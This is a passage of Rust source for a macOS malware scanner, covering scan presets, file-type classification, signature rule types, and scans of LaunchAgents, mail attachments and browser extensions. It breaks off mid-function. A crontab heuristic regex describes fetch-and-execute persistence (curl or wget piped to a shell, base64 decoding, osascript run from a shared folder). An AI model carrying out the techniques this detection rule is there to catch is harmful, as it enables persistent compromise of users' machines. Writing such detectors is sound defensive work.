use crate::core::{CancellationToken, Result as NocruftResult, ScanCategory, ScanNode};
use crate::folder_intel::collect_fsevents_multi;
use crate::fs_guard::{inspect_codesign, measure_path};
use crate::kb::{SecurityAlert, StateDb};
use crate::scanners::{ScanContext, wrap_group};
use regex::Regex;
use serde::{Deserialize, Serialize};
use sha2::{Digest, Sha256};
use std::collections::{BTreeMap, BTreeSet, HashMap, HashSet};
use std::fs;
use std::io::Read;
use std::os::unix::fs::MetadataExt;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};

/// Scan configuration presets.
#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize, Default)]
#[serde(rename_all = "snake_case")]
pub enum MalwareScanMode {
    Fast,
    #[default]
    Default,
    Smart,
    Protected,
    Paranoid,
}

impl std::str::FromStr for MalwareScanMode {
    type Err = String;

    fn from_str(s: &str) -> std::result::Result<Self, Self::Err> {
        match s.trim().to_ascii_lowercase().as_str() {
            "fast" => Ok(Self::Fast),
            "default" => Ok(Self::Default),
            "smart" => Ok(Self::Smart),
            "protected" => Ok(Self::Protected),
            "paranoid" => Ok(Self::Paranoid),
            other => Err(format!(
                "unknown malware scan mode '{other}' (expected fast|default|smart|protected|paranoid)"
            )),
        }
    }
}

/// Scanner operational thresholds matching `PANScanConfiguration` and `ArchiveUnpackerConfiguration`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MalwareScanConfig {
    pub mode: MalwareScanMode,
    pub scan_mode_id: u8,
    pub scan_archives: bool,
    pub scan_dmgs: bool,
    pub scan_pkgs: bool,
    pub scan_pua: bool,
    pub include_ignored: bool,
    /// Include the `*_Extended` rule tables from the shipped signature database
    /// (enabled by the Protected and Paranoid presets, matching
    /// `extendedRulesUsageEnabled` in `PANScanConfiguration`).
    pub extended_rules: bool,
    pub check_revocation: bool,
    pub max_yara_file_size: u64,
    pub max_archive_file_size: u64,
    pub max_archive_total_uncompressed: u64,
    pub max_archive_extracted_files: usize,
    pub max_archive_compression_ratio: f64,
    pub max_container_depth: usize,
    pub chunk_size: usize,
}

impl MalwareScanConfig {
    pub fn for_mode(mode: MalwareScanMode) -> Self {
        const MIB: u64 = 1024 * 1024;
        const GIB: u64 = 1024 * 1024 * 1024;
        match mode {
            MalwareScanMode::Fast => Self {
                mode,
                scan_mode_id: 1,
                scan_archives: false,
                scan_dmgs: false,
                scan_pkgs: false,
                scan_pua: false,
                include_ignored: false,
                extended_rules: false,
                check_revocation: false,
                max_yara_file_size: 50 * MIB,
                max_archive_file_size: 100 * MIB,
                max_archive_total_uncompressed: 10 * GIB,
                max_archive_extracted_files: 10_000,
                max_archive_compression_ratio: 500.0,
                max_container_depth: 2,
                chunk_size: 500,
            },
            MalwareScanMode::Default => Self {
                mode,
                scan_mode_id: 2,
                scan_archives: false,
                scan_dmgs: true,
                scan_pkgs: true,
                scan_pua: false,
                include_ignored: false,
                extended_rules: false,
                check_revocation: false,
                max_yara_file_size: 50 * MIB,
                max_archive_file_size: 100 * MIB,
                max_archive_total_uncompressed: 10 * GIB,
                max_archive_extracted_files: 10_000,
                max_archive_compression_ratio: 500.0,
                max_container_depth: 3,
                chunk_size: 500,
            },
            MalwareScanMode::Smart => Self {
                scan_mode_id: 5,
                mode,
                // Smart: quick, targeted scan — hashes + YARA on user locations,
                // no archive unpacking, revocation check enabled.
                scan_archives: false,
                scan_dmgs: false,
                scan_pkgs: false,
                scan_pua: false,
                include_ignored: false,
                extended_rules: false,
                check_revocation: true,
                max_yara_file_size: 20 * MIB,
                max_archive_file_size: 100 * MIB,
                max_archive_total_uncompressed: 10 * GIB,
                max_archive_extracted_files: 10_000,
                max_archive_compression_ratio: 500.0,
                max_container_depth: 2,
                chunk_size: 500,
            },
            MalwareScanMode::Protected => Self {
                mode,
                scan_mode_id: 3,
                scan_archives: true,
                scan_dmgs: true,
                scan_pkgs: true,
                scan_pua: true,
                include_ignored: false,
                extended_rules: true,
                check_revocation: true,
                max_yara_file_size: 50 * MIB,
                max_archive_file_size: 100 * MIB,
                max_archive_total_uncompressed: 10 * GIB,
                max_archive_extracted_files: 10_000,
                max_archive_compression_ratio: 500.0,
                max_container_depth: 5,
                chunk_size: 500,
            },
            MalwareScanMode::Paranoid => Self {
                mode,
                scan_mode_id: 4,
                scan_archives: true,
                scan_dmgs: true,
                scan_pkgs: true,
                scan_pua: true,
                include_ignored: true,
                extended_rules: true,
                check_revocation: true,
                max_yara_file_size: 300 * MIB,
                max_archive_file_size: 512 * MIB,
                max_archive_total_uncompressed: 10 * GIB,
                max_archive_extracted_files: 10_000,
                max_archive_compression_ratio: 500.0,
                max_container_depth: 20,
                chunk_size: 500,
            },
        }
    }
}

/// First-stage `FileTypesYara` classification so YARA/byte rules avoid unnecessary full scans.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FileMagicKind {
    MachO,
    Script,
    ZipArchive,
    TarArchive,
    Pkg,
    Dmg,
    Plist,
    Other,
}

impl FileMagicKind {
    pub fn as_str(self) -> &'static str {
        match self {
            Self::MachO => "macho",
            Self::Script => "script",
            Self::ZipArchive => "zip",
            Self::TarArchive => "tar",
            Self::Pkg => "pkg",
            Self::Dmg => "dmg",
            Self::Plist => "plist",
            Self::Other => "other",
        }
    }
}

pub fn classify_file_magic(path: &Path, head: &[u8]) -> FileMagicKind {
    if head.len() >= 4 {
        let m = [head[0], head[1], head[2], head[3]];
        if matches!(
            m,
            [0xFE, 0xED, 0xFA, 0xCE]
                | [0xFE, 0xED, 0xFA, 0xCF]
                | [0xCE, 0xFA, 0xED, 0xFE]
                | [0xCF, 0xFA, 0xED, 0xFE]
                | [0xCA, 0xFE, 0xBA, 0xBE]
                | [0xBE, 0xBA, 0xFE, 0xCA]
                | [0xCA, 0xFE, 0xBA, 0xBF]
                | [0xBF, 0xBA, 0xFE, 0xCA]
        ) {
            return FileMagicKind::MachO;
        }
        if m == *b"xar!" {
            return FileMagicKind::Pkg;
        }
        if m == *b"PK\x03\x04" || m == *b"PK\x05\x06" {
            return FileMagicKind::ZipArchive;
        }
    }
    if head.starts_with(b"bplist00")
        || (head.starts_with(b"<?xml") && head.windows(6).any(|w| w == b"<plist"))
    {
        return FileMagicKind::Plist;
    }
    if head.starts_with(b"#!") || head.starts_with(b"<?php") {
        return FileMagicKind::Script;
    }
    if head.starts_with(b"\x1f\x8b")
        || head.starts_with(b"BZh")
        || head.starts_with(b"\xfd7zXZ\x00")
        || (head.len() > 262 && &head[257..262] == b"ustar")
    {
        return FileMagicKind::TarArchive;
    }
    match path
        .extension()
        .and_then(|e| e.to_str())
        .map(|s| s.to_ascii_lowercase())
        .as_deref()
    {
        Some("pkg" | "mpkg") => FileMagicKind::Pkg,
        Some("dmg" | "sparseimage" | "sparsebundle") => FileMagicKind::Dmg,
        Some("zip" | "crx" | "jar") => FileMagicKind::ZipArchive,
        Some("tar" | "tgz" | "tbz2" | "txz" | "gz" | "bz2" | "xz") => FileMagicKind::TarArchive,
        Some(
            "sh" | "zsh" | "command" | "py" | "pyw" | "rb" | "pl" | "pm" | "scpt"
                | "applescript" | "js" | "mjs" | "cjs" | "jsx",
        ) => FileMagicKind::Script,
        Some("plist") => FileMagicKind::Plist,
        Some("dylib" | "so" | "bundle" | "framework") => FileMagicKind::MachO,
        _ => FileMagicKind::Other,
    }
}

const DEFAULT_EXCLUDED_SUBPATHS: &[&str] = &[
    "/Library/Caches/GeoServices",
    "/Library/Caches/CloudKit",
    "/Library/Caches/Adobe",
    "/Library/Caches/com.apple.iconservices.store",
    "/Library/Caches/com.operasoftware.Opera/Cache",
    "/Library/Application Support/ApplePushService",
    "/Library/Application Support/Charles/certs",
    "/Library/Application Support/CloudDocs",
    "/Library/Application Support/Slack/Cache",
    "/Library/Application Support/Raindrop.io/Cache",
    "/Library/Application Support/com.apple.TCC",
];

/// Default excluded subpaths so noisy caches are skipped outside Paranoid mode.
pub fn is_default_excluded(path: &Path) -> bool {
    let s = path.to_string_lossy().to_ascii_lowercase();
    DEFAULT_EXCLUDED_SUBPATHS.iter().any(|sub| {
        let sub_lc = sub.to_ascii_lowercase();
        s.ends_with(&sub_lc)
            || s.match_indices(&sub_lc)
                .any(|(idx, _)| s.as_bytes().get(idx.saturating_add(sub_lc.len())) == Some(&b'/'))
    })
}

/// Threat rule classes matching `MalwareRulesRoutines.framework`.
#[derive(Debug, Clone, Serialize, Deserialize)]
#[serde(tag = "kind", rename_all = "snake_case")]
pub enum MalwareRule {
    HashSize {
        malware_id: String,
        size: u64,
        sha256: String,
    },
    PathPattern {
        malware_id: String,
        /// Literal path or `~`-prefixed path from `MalwareRulePath.Path`.
        #[serde(default)]
        path: Option<String>,
        /// Optional filename regex from `MalwareRulePath.NameRegex`.
        #[serde(default)]
        name_regex: String,
        contents_regex: Option<String>,
    },
    LaunchAgent {
        malware_id: String,
        name_regex: String,
        contents_regex: Option<String>,
    },
    BytePattern {
        malware_id: String,
        file_extension: Option<String>,
        #[serde(default)]
        file_type: Option<String>,
        hex_or_ascii_substring: String,
    },
    ChromeExtension {
        malware_id: String,
        extension_id: String,
        /// Optional regex from `MalwareRuleChromeExtension.ContentsRegex`.
        #[serde(default)]
        contents_regex: Option<String>,
    },
    SafariExtension {
        malware_id: String,
        name_regex: String,
    },
    TeamIdentifier {
        malware_id: String,
        team_id: String,
    },
    ConfigurationProfile {
        malware_id: String,
        name_regex: String,
    },
    SafariHomepage {
        malware_id: String,
        url_regex: String,
    },
    CrontabPattern {
        malware_id: String,
        command_regex: String,
    },
}

/// Malware family record from the `Malware` table of the shipped signature DB.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct MalwareInfo {
    pub name: String,
    #[serde(rename = "type", default)]
    pub kind: String,
    #[serde(default)]
    pub info_link: String,
}

/// One YARA rule from `MalwareRuleYara` / `MalwareRuleYara_Extended`.
#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct YaraRule {
    #[serde(default)]
    pub rule_id: String,
    pub malware_id: String,
    pub category: String,
    /// Complete YARA source (`rule ... { ... }`).
    #[serde(alias = "yara_rule", alias = "rule")]
    pub source: String,
    #[serde(default)]
    pub extended: bool,
}

/// One `MalwareRuleSectionHashData` entry (5.6.x): SHA-256 of a single Mach-O
/// `Segment.Section` (e.g. `__TEXT.__text`) identifying a malware family.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct SectionHashRule {
    #[serde(default)]
    pub rule_id: String,
    #[serde(default)]
    pub malware_id: String,
    #[serde(default)]
    pub segment: String,
    #[serde(default)]
    pub section: String,
    #[serde(default)]
    pub size: u64,
    #[serde(default)]
    pub hash: String,
    #[serde(default, skip_serializing_if = "std::ops::Not::not")]
    pub extended: bool,
}

/// One `BehaviorRule` entry (5.6.x): process-lineage / file-event correlation.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct BehaviorRule {
    #[serde(default)]
    pub unique_rule_id: String,
    #[serde(default)]
    pub rule_id: String,
    #[serde(default)]
    pub action: String,
    #[serde(default)]
    pub rule_json: serde_json::Value,
}

/// `ScanTargetPath` row: a root the engine scans at a given risk score.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ScanTargetPath {
    #[serde(default)]
    pub path_id: String,
    #[serde(default)]
    pub path_pattern: String,
    #[serde(default)]
    pub risk_score: i64,
    #[serde(default)]
    pub scan_depth_limit: Option<i64>,
    #[serde(default)]
    pub enumeration_strategy: Option<i64>,
    #[serde(default)]
    pub is_root_required: Option<i64>,
    #[serde(default)]
    pub base_version: String,
    #[serde(default)]
    pub detection_method: Option<i64>,
    #[serde(default)]
    pub description: String,
}

/// `ScanExclusionPath` row: a prefix excluded while scanning its `ScanPathID` root.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct ScanExclusionPath {
    #[serde(default)]
    pub scan_path_id: String,
    #[serde(default)]
    pub exclusion_patterns: String,
    #[serde(default)]
    pub exclusion_description: String,
}

/// Complete threat ruleset including `IgnoreRuleTeamID` allowlist, YARA sources,
/// and the `Malware` metadata table from the shipped signature DB.
#[derive(Debug, Clone, Default, Serialize, Deserialize)]
pub struct MalwareRuleset {
    #[serde(default)]
    pub ignored_team_ids: BTreeSet<String>,
    #[serde(default)]
    pub rules: Vec<MalwareRule>,
    /// `*_Extended` tables, enabled only by Protected/Paranoid presets.
    #[serde(default)]
    pub extended_rules: Vec<MalwareRule>,
    #[serde(default)]
    pub yara_rules: Vec<YaraRule>,
    /// Category -> dependency source (`import "macho"`, private helper rules).
    #[serde(default)]
    pub yara_dependencies: BTreeMap<String, String>,
    #[serde(default)]
    pub malware: BTreeMap<String, MalwareInfo>,
    #[serde(default)]
    pub source_version: Option<String>,
    #[serde(default)]
    pub update_date: Option<String>,
    /// `MalwareRuleSectionHashData` (5.6.x): per-section Mach-O hashes.
    #[serde(default)]
    pub section_hash_rules: Vec<SectionHashRule>,
    /// `BehaviorRule` (5.6.x): process-lineage correlation rules.
    #[serde(default)]
    pub behavior_rules: Vec<BehaviorRule>,
    /// `ScanTargetPath` (5.6.x): engine scan roots by risk score.
    #[serde(default)]
    pub scan_target_paths: Vec<ScanTargetPath>,
    /// `ScanExclusionPath` (5.6.x): per-root scan exclusions.
    #[serde(default)]
    pub scan_exclusion_paths: Vec<ScanExclusionPath>,
    /// Optional detached ECDSA P-256 signature (base64, over the SHA-256 of the
    /// canonical JSON of this ruleset with `signature` cleared). Verified by
    /// `rule_sign::verify_ruleset` before a custom rule pack is trusted.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub signature: Option<String>,
}

/// Loads the bundled universal rule pack (`data/nocruft_rules.json.gz`)
/// and appends a small open heuristic set for persistence/hijack patterns that
/// are not covered by the `MalwareRule*` tables.
fn cached_regex(pattern: &str) -> Option<Regex> {
    use std::sync::{Mutex, OnceLock};
    const MAX_CACHED_REGEXES: usize = 4096;
    static CACHE: OnceLock<Mutex<HashMap<String, Option<Regex>>>> = OnceLock::new();
    let cache = CACHE.get_or_init(|| Mutex::new(HashMap::new()));
    if let Ok(guard) = cache.lock()
        && let Some(hit) = guard.get(pattern)
    {
        return hit.clone();
    }
    let compiled = Regex::new(pattern).ok();
    if let Ok(mut guard) = cache.lock()
        && guard.len() < MAX_CACHED_REGEXES
    {
        guard.insert(pattern.to_string(), compiled.clone());
    }
    compiled
}

pub fn default_open_ruleset() -> MalwareRuleset {
    let mut ruleset = crate::malware_db::bundled_ruleset().clone();
    ruleset.rules.extend(open_heuristic_rules());
    let custom_path = crate::rule_sign::rules_dir().join("custom_yara.json");
    if let Ok(bytes) =
        crate::fs_guard::read_file_bytes_bounded_nofollow(&custom_path, 32 * 1024 * 1024)
        && let Ok(extra) = serde_json::from_slice::<Vec<YaraRule>>(&bytes)
    {
        let mut seen: std::collections::HashSet<(String, String)> = ruleset
            .yara_rules
            .iter()
            .map(|r| (r.category.clone(), r.rule_id.clone()))
            .collect();
        for r in extra {
            if seen.insert((r.category.clone(), r.rule_id.clone())) {
                ruleset.yara_rules.push(r);
            }
        }
    }
    let universal_path = crate::rule_sign::rules_dir().join("nocruft_rules.json");
    if universal_path.is_file() {
        match crate::rule_pack::load_pack_from_path_with_cache(&universal_path, true, None) {
            Ok(compiled) => crate::rule_pack::merge_into_ruleset(&mut ruleset, compiled),
            Err(err) => eprintln!(
                "warning: ignoring invalid {}: {err}",
                universal_path.display()
            ),
        }
    }
    ruleset
}

/// Small offline heuristic set kept alongside the shipped database.
pub fn open_heuristic_rules() -> Vec<MalwareRule> {
    vec![
        MalwareRule::LaunchAgent {
            malware_id: "Adware.Pirrit.LaunchAgent".into(),
            name_regex: r"(?i)pirrit|genieo|spigot|mackeeper|shlayer|bundlore|adload".into(),
            contents_regex: None,
        },
        MalwareRule::SafariHomepage {
            malware_id: "Hijacker.SearchBaron.SafariHomepage".into(),
            url_regex: r"(?i)searchmarquis|searchbaron|myway|trovi|conduit|weknow\.ac".into(),
        },
        MalwareRule::ConfigurationProfile {
            malware_id: "Adware.AdminPrefsProfile".into(),
            name_regex: r"(?i)adload|searchmarquis|com\.anysearch".into(),
        },
        MalwareRule::CrontabPattern {
            malware_id: "OSX.SuspiciousCrontab".into(),
            command_regex: r"(?i)(curl|wget)[^|]*\|\s*(sh|bash|zsh)|base64\s+-D|/Users/Shared/.*(osascript|python)".into(),
        },
    ]
}

/// Scans `roots` + LaunchAgents + Chrome/Safari Extensions/Preferences + Configuration Profiles
/// using Default configuration and no persistent ScanCache.
pub fn scan_malware(
    ctx: &ScanContext,
    roots: &[PathBuf],
    ruleset: &MalwareRuleset,
) -> Option<ScanNode> {
    scan_malware_with_config(
        ctx,
        roots,
        ruleset,
        &MalwareScanConfig::for_mode(MalwareScanMode::Default),
        None,
    )
}

struct CompiledPathRule<'a> {
    malware_id: &'a str,
    name_re: Option<Regex>,
    content_re: Option<Regex>,
}
type ByteRule<'a> = (&'a str, Option<&'a str>, Option<&'a str>, &'a str);

struct CompiledRules<'a> {
    rules_ver: String,
    ignored_team_ids: &'a BTreeSet<String>,
    hash_by_size: HashMap<u64, Vec<(&'a str, &'a str)>>,
    path_rules: Vec<CompiledPathRule<'a>>,
    path_rule_index: HashMap<String, Vec<usize>>,
    unrestricted_path_rules: Vec<usize>,
    byte_rules: Vec<ByteRule<'a>>,
    banned_teams: Vec<(&'a str, &'a str)>,
    yara: Option<&'a crate::yara_engine::YaraEngine>,
    section_hash: &'a crate::section_hash::SectionHashIndex,
    malware: &'a BTreeMap<String, MalwareInfo>,
    config: &'a MalwareScanConfig,
}

/// Full malware scanner supporting scan presets, exclusion filters,
/// two-stage file-type classification, boolean YARA-lite rules, `Security.framework` signing/revocation,
/// bounded archive/PKG/DMG unpacking, CronTabs, Mail Attachments, `libproc` running processes,
/// and persistent SQLite `ScanCache`.
pub fn scan_malware_with_config(
    ctx: &ScanContext,
    roots: &[PathBuf],
    ruleset: &MalwareRuleset,
    config: &MalwareScanConfig,
    cache_db: Option<&StateDb>,
) -> Option<ScanNode> {
    scan_malware_with_config_for_peer(ctx, roots, ruleset, config, cache_db, None)
}

/// Same as `scan_malware_with_config`, but scopes crontab inspection when invoked on behalf of a
/// non-root Unix socket peer (`peer_uid = Some(uid)` with `uid != 0`) so other users' crontab lines
/// are never leaked.
pub fn scan_malware_with_config_for_peer(
    ctx: &ScanContext,
    roots: &[PathBuf],
    ruleset: &MalwareRuleset,
    config: &MalwareScanConfig,
    cache_db: Option<&StateDb>,
    peer_uid: Option<u32>,
) -> Option<ScanNode> {
    let mut findings = Vec::new();
    let mut seen_paths = HashSet::new();
    let rules_ver = compute_rules_version(ruleset, config);

    let mut hash_by_size: HashMap<u64, Vec<(&str, &str)>> = HashMap::new();
    let mut path_rules: Vec<CompiledPathRule<'_>> = Vec::new();
    let mut path_rule_index: HashMap<String, Vec<usize>> = HashMap::new();
    let mut unrestricted_path_rules: Vec<usize> = Vec::new();
    let mut byte_rules: Vec<ByteRule<'_>> = Vec::new();
    let mut banned_teams: Vec<(&str, &str)> = Vec::new();
    let mut cron_rules: Vec<(&str, Regex)> = Vec::new();
    let mut launch_rules: Vec<(&str, Regex, Option<Regex>)> = Vec::new();
    let mut safari_ext_rules: Vec<(&str, Regex)> = Vec::new();
    let mut homepage_rules: Vec<(&str, Regex)> = Vec::new();
    let mut chrome_rules: Vec<(&str, &str, Option<Regex>)> = Vec::new();

    let mut active_rules: Vec<&MalwareRule> = ruleset.rules.iter().collect();
    if config.extended_rules {
        active_rules.extend(ruleset.extended_rules.iter());
    }

    for r in &active_rules {
        match r {
            MalwareRule::HashSize {
                malware_id,
                size,
                sha256,
            } => {
                hash_by_size
                    .entry(*size)
                    .or_default()
                    .push((malware_id.as_str(), sha256.as_str()));
            }
            MalwareRule::PathPattern {
                malware_id,
                path,
                name_regex,
                contents_regex,
            } => {
                let name_re = if name_regex.is_empty() {
                    None
                } else {
                    cached_regex(name_regex)
                };
                if name_regex.is_empty() || name_re.is_some() {
                    let targets = match path {
                        Some(raw) => {
                            let compiled_targets = compile_rule_path_targets(raw, &ctx.home);
                            if compiled_targets.is_empty() {
                                continue;
                            }
                            Some(compiled_targets)
                        }
                        None => None,
                    };
                    let content_re = match contents_regex.as_deref() {
                        Some(s) => match cached_regex(s) {
                            Some(re) => Some(re),
                            None => continue,
                        },
                        None => None,
                    };
                    let idx = path_rules.len();
                    if let Some(ref ts) = targets {
                        for target in ts {
                            path_rule_index.entry(target.clone()).or_default().push(idx);
                        }
                    } else {
                        unrestricted_path_rules.push(idx);
                    }
                    path_rules.push(CompiledPathRule {
                        malware_id: malware_id.as_str(),
                        name_re,
                        content_re,
                    });
                }
            }
            MalwareRule::BytePattern {
                malware_id,
                file_extension,
                file_type,
                hex_or_ascii_substring,
            } => {
                byte_rules.push((
                    malware_id.as_str(),
                    file_extension.as_deref(),
                    file_type.as_deref(),
                    hex_or_ascii_substring.as_str(),
                ));
            }
            MalwareRule::TeamIdentifier {
                malware_id,
                team_id,
            } => {
                banned_teams.push((malware_id.as_str(), team_id.as_str()));
            }
            MalwareRule::CrontabPattern {
                malware_id,
                command_regex,
            } => {
                if let Some(re) = cached_regex(command_regex) {
                    cron_rules.push((malware_id.as_str(), re));
                }
            }
            MalwareRule::LaunchAgent {
                malware_id,
                name_regex,
                contents_regex,
            } => {
                let Some(name_re) = cached_regex(name_regex) else {
                    continue;
                };
                let content_re = match contents_regex.as_deref() {
                    None => None,
                    Some(cr) => match cached_regex(cr) {
                        Some(re) => Some(re),
                        None => continue,
                    },
                };
                // Skip degenerate empty-contents LaunchAgent regexes shipped in legacy tables
                // (e.g. `.*`, `com\..*`, `a`, `agent`, `dock`) that match normal macOS plists.
                if content_re.is_none()
                    && [
                        "com.apple.Safari.plist",
                        "com.apple.Dock.plist",
                        "com.google.keystone.agent.plist",
                        "org.mozilla.update.agent.plist",
                        "com.example.app.plist",
                        "a.plist",
                    ]
                    .iter()
                    .any(|canary| {
                        name_re.is_match(canary)
                            || name_re.is_match(&canary.to_ascii_lowercase())
                    })
                {
                    continue;
                }
                launch_rules.push((malware_id.as_str(), name_re, content_re));
            }
            MalwareRule::SafariExtension {
                malware_id,
                name_regex,
            } => {
                if let Some(name_re) = cached_regex(name_regex) {
                    safari_ext_rules.push((malware_id.as_str(), name_re));
                }
            }
            MalwareRule::SafariHomepage {
                malware_id,
                url_regex,
            } => {
                if let Some(url_re) = cached_regex(url_regex) {
                    homepage_rules.push((malware_id.as_str(), url_re));
                }
            }
            MalwareRule::ChromeExtension {
                malware_id,
                extension_id,
                contents_regex,
            } if config.scan_pua || !is_pua_malware_id(malware_id, &ruleset.malware) => {
                let valid_ext_id = !extension_id.is_empty()
                    && !extension_id.contains('/')
                    && !extension_id.contains('\\')
                    && extension_id != "."
                    && extension_id != "..";
                if !valid_ext_id {
                    continue;
                }
                let content_re = match contents_regex.as_deref().filter(|p| !p.is_empty()) {
                    Some(pat) => match cached_regex(pat) {
                        Some(re) => Some(re),
                        None => continue,
                    },
                    None => None,
                };
                chrome_rules.push((malware_id.as_str(), extension_id.as_str(), content_re));
            }
            _ => {}
        }
    }

    let yara_engine = crate::yara_engine::compile_cached(
        ruleset.source_version.as_deref(),
        config.extended_rules,
        &ruleset.yara_rules,
        &ruleset.yara_dependencies,
    );

    let mut section_hash: crate::section_hash::SectionHashIndex = HashMap::new();
    for rule in &ruleset.section_hash_rules {
        if (rule.extended && !config.extended_rules)
            || rule.hash.is_empty()
            || rule.segment.is_empty()
            || rule.section.is_empty()
        {
            continue;
        }
        section_hash
            .entry((rule.segment.clone(), rule.section.clone()))
            .or_default()
            .entry(rule.size)
            .or_default()
            .push((rule.malware_id.clone(), rule.hash.clone()));
    }

    let compiled = CompiledRules {
        rules_ver,
        ignored_team_ids: &ruleset.ignored_team_ids,
        hash_by_size,
        path_rules,
        path_rule_index,
        unrestricted_path_rules,
        byte_rules,
        banned_teams,
        yara: yara_engine.as_deref(),
        section_hash: &section_hash,
        malware: &ruleset.malware,
        config,
    };

    let is_non_root_peer = peer_uid.is_some_and(|u| u != 0);
    let peer_allowed_roots: Option<Vec<PathBuf>> = is_non_root_peer.then(|| {
        let mut allowed = Vec::new();
        for r in roots {
            if crate::fs_guard::ensure_no_symlink_chain(r).is_ok()
                && let Ok(c) = fs::canonicalize(r)
            {
                allowed.push(crate::fs_guard::norm_path_key_icase(&c));
            }
        }
        let mail_root = ctx.home.join("Library/Mail");
        if crate::fs_guard::ensure_no_symlink_chain(&mail_root).is_ok()
            && let Ok(c) = fs::canonicalize(&mail_root)
        {
            allowed.push(crate::fs_guard::norm_path_key_icase(&c));
        }
        allowed
    });

    // 1. Filesystem scan over target roots (including nested zip/tar/pkg/dmg when enabled)
    let mut scan_budget = ArchiveBudget::from_config(config);
    scan_filesystem_roots(
        ctx,
        roots,
        &compiled,
        0,
        None,
        peer_allowed_roots.as_deref(),
        cache_db,
        Some(&mut scan_budget),
        &mut findings,
        &mut seen_paths,
    );

    let peer_chain_ok = |p: &Path| !is_non_root_peer || crate::fs_guard::ensure_no_symlink_chain(p).is_ok();

    // 1b. Mail Attachments (`~/Library/Mail/**/Attachments`)
    let mail_dir = ctx.home.join("Library/Mail");
    if peer_chain_ok(&mail_dir) && mail_dir.is_dir() {
        let mut att_roots = Vec::new();
        for ent in walkdir::WalkDir::new(&mail_dir)
            .follow_links(false)
            .follow_root_links(false)
            .into_iter()
            .flatten()
        {
            if ent.file_type().is_dir() && ent.file_name() == "Attachments" {
                att_roots.push(ent.path().to_path_buf());
            }
        }
        if !att_roots.is_empty() {
            scan_filesystem_roots(
                ctx,
                &att_roots,
                &compiled,
                0,
                None,
                peer_allowed_roots.as_deref(),
                cache_db,
                Some(&mut scan_budget),
                &mut findings,
                &mut seen_paths,
            );
        }
    }

    // 2. LaunchAgents rules
    for dir in [
        ctx.home.join("Library/LaunchAgents"),
        ctx.system_library.join("LaunchAgents"),
        ctx.system_library.join("LaunchDaemons"),
    ] {
        if !peer_chain_ok(&dir) {
            continue;
        }
        let Ok(rd) = fs::read_dir(&dir) else { continue };
        for ent in rd.flatten() {
            if ent.file_type().is_ok_and(|t| t.is_symlink()) {
                continue;
            }
            let p = ent.path();
            if !config.include_ignored && ctx.is_skipped(&p, "malware") {
                continue;
            }
            let fname = ent.file_name().to_string_lossy().to_string();
            for (malware_id, name_re, content_re) in &launch_rules {
                if !config.scan_pua && is_pua_malware_id(malware_id, &ruleset.malware) {
                    continue;
                }
                if name_re.is_match(&fname) {
                    let content_ok = match content_re {
                        None => true,
                        Some(cr) => read_plist_text_bounded(&p, 1024 * 1024)
                            .is_some_and(|txt| cr.is_match(&txt)),
                    };
                    if content_ok && seen_paths.insert(p.clone()) {
                        findings.push(make_threat_node(&p, malware_id, 4096, &ctx.cancel));
                    }
                }
            }
        }
    }

    // 3. Chrome / Chromium Extension rules across Default and Profile *
    let chromium_dirs = [
        ctx.home.join("Library/Application Support/Google/Chrome"),
        ctx.home
            .join("Library/Application Support/BraveSoftware/Brave-Browser"),
        ctx.home.join("Library/Application Support/Microsoft Edge"),
        ctx.home.join("Library/Application Support/Arc/User Data"),
    ];
    for base in chromium_dirs {
        if !peer_chain_ok(&base) || !base.is_dir() {
            continue;
        }
        let mut prof_dirs = vec![base.join("Default")];
        if let Ok(rd) = fs::read_dir(&base) {
            for ent in rd.flatten() {
                if ent.file_name().to_string_lossy().starts_with("Profile ") {
                    prof_dirs.push(ent.path());
                }
            }
        }
        for prof in prof_dirs {
            if !peer_chain_ok(&prof) {
                continue;
            }
            let ext_dir = prof.join("Extensions");
            if !peer_chain_ok(&ext_dir) || !ext_dir.is_dir() {
                continue;
            }
            for (malware_id, extension_id, content_re) in &chrome_rules {
                let target = ext_dir.join(extension_id);
                if !config.include_ignored && ctx.is_skipped(&target, "malware") {
                    continue;
                }
                if fs::symlink_metadata(&target).is_ok_and(|m| m.file_type().is_dir())
                    && chrome_extension_contents_match(&target, content_re.as_ref())
                    && seen_paths.insert(target.clone())
                {
                    let sz = measure_path(&target, &ctx.cancel).physical_bytes;
                    findings.push(make_threat_node(&target, malware_id, sz, &ctx.cancel));
                }
            }
        }
    }

    // 4. Safari Extension rules
    for saf_dir in [
        ctx.home
            .join("Library/Containers/com.apple.Safari/Data/Library/Safari/AppExtensions"),
        ctx.home.join("Library/Safari/Extensions"),
    ] {
        if !peer_chain_ok(&saf_dir) {
            continue;
        }
        let Ok(rd) = fs::read_dir(&saf_dir) else {
            continue;
        };
        for ent in rd.flatten() {
            if ent.file_type().is_ok_and(|t| t.is_symlink()) {
                continue;
            }
            let p = ent.path();
            if !config.include_ignored && ctx.is_skipped(&p, "malware") {
                continue;
            }
            let fname = ent.file_name().to_string_lossy().to_string();
            for (malware_id, name_re) in &safari_ext_rules {
                if !config.scan_pua && is_pua_malware_id(malware_id, &ruleset.malware) {
                    continue;
                }
                if name_re.is_match(&fname) && seen_paths.insert(p.clone()) {
                    let sz = measure_path(&p, &ctx.cancel).physical_bytes;
                    findings.push(make_threat_node(&p, malware_id, sz.max(4096), &ctx.cancel));
                }
            }
        }
    }

    // 5. Safari Homepage Hijacker rules (open with O_NOFOLLOW + size cap so a
    //    non-root peer cannot redirect root `nocruft-agent` to another user's plist or FIFO).
    for saf_plist in [
        ctx.home.join(
            "Library/Containers/com.apple.Safari/Data/Library/Preferences/com.apple.Safari.plist",
        ),
        ctx.home.join("Library/Preferences/com.apple.Safari.plist"),
    ] {
        if !peer_chain_ok(&saf_plist)
            || (!config.include_ignored && ctx.is_skipped(&saf_plist, "malware"))
        {
            continue;
        }
        if let Some(plist::Value::Dictionary(dict)) =
            read_plist_value_bounded(&saf_plist, 1024 * 1024)
        {
            let hp = dict
                .get("HomePage")
                .and_then(|v| v.as_string())
                .unwrap_or("");
            let ntp = dict
